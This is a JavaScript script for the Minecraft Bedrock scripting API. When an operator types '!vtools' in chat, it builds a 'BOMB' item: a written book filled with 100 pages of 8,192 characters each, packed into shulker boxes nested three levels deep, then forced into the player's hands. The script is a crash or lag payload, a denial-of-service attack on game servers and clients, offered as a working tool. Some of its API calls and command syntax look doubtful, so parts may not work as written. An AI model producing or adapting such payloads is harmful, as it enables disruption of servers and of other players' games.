import { world, system } from "@minecraft/server";

world.afterEvents.chatSubscribe.subscribe((event) => {
    if (event.message === "!vtools") {
        let player = event.sender;
        
        // Only OPs can use this
        if (!player.isOp()) return;

        player.sendMessage("§4§l[Viros] Item received. Be careful.");

        // Generate 100 pages of max-length text for the book
        let maxPages = Array(100).fill(`"${"X".repeat(8192)}"`).join(",");
        
        // Build the base Shulker Box (1 maxed book, 26 empty slots)
        let baseShulker = `{"item":{"id":"minecraft:shulker_box","count":1,"components":{"minecraft:inventory":{"inventory":[{"slot":0,"item":{"id":"minecraft:written_book","count":1,"components":{"minecraft:written_book_content":{"pages":[${maxPages}],"author":"VIRODA1","title":"BOMB","generation":3}}}}`;
        
        for (let i = 1; i <= 26; i++) {
            baseShulker += `,{"slot":${i},"item":{"id":"minecraft:air","count":1}}`;
        }
        baseShulker += `],"slot":0}}}}`;

        // Recursively nest the shulkers 3 times deep
        let shulkerBomb = baseShulker;
        for (let i = 0; i < 3; i++) {
            let nextLayer = shulkerBomb;
            for (let s = 1; s <= 26; s++) {
                nextLayer = nextLayer.replace(
                    `{"slot":${s},"item":{"id":"minecraft:air","count":1}}`, 
                    `{"slot":${s},"item":{"id":"minecraft:shulker_box","count":1,"components":{"minecraft:inventory":{"inventory":[${shulkerBomb}],"slot":0}}}}`
                );
            }
            shulkerBomb = nextLayer;
        }

        // Force the item into the player's hands
        system.run(() => {
            try {
                player.runCommand(`replaceitem entity @s slot.weapon.mainhand 0 shulker_box 1 0 ${shulkerBomb}`);
                player.runCommand(`replaceitem entity @s slot.weapon.offhand 0 shulker_box 1 0 ${shulkerBomb}`);
            } catch (e) {
                // Fallback if the data is too huge for the replaceitem string limit
                player.runCommand(`give @s shulker_box`);
                player.sendMessage("§cData payload too massive, gave base shulker.");
            }
        });
    }
});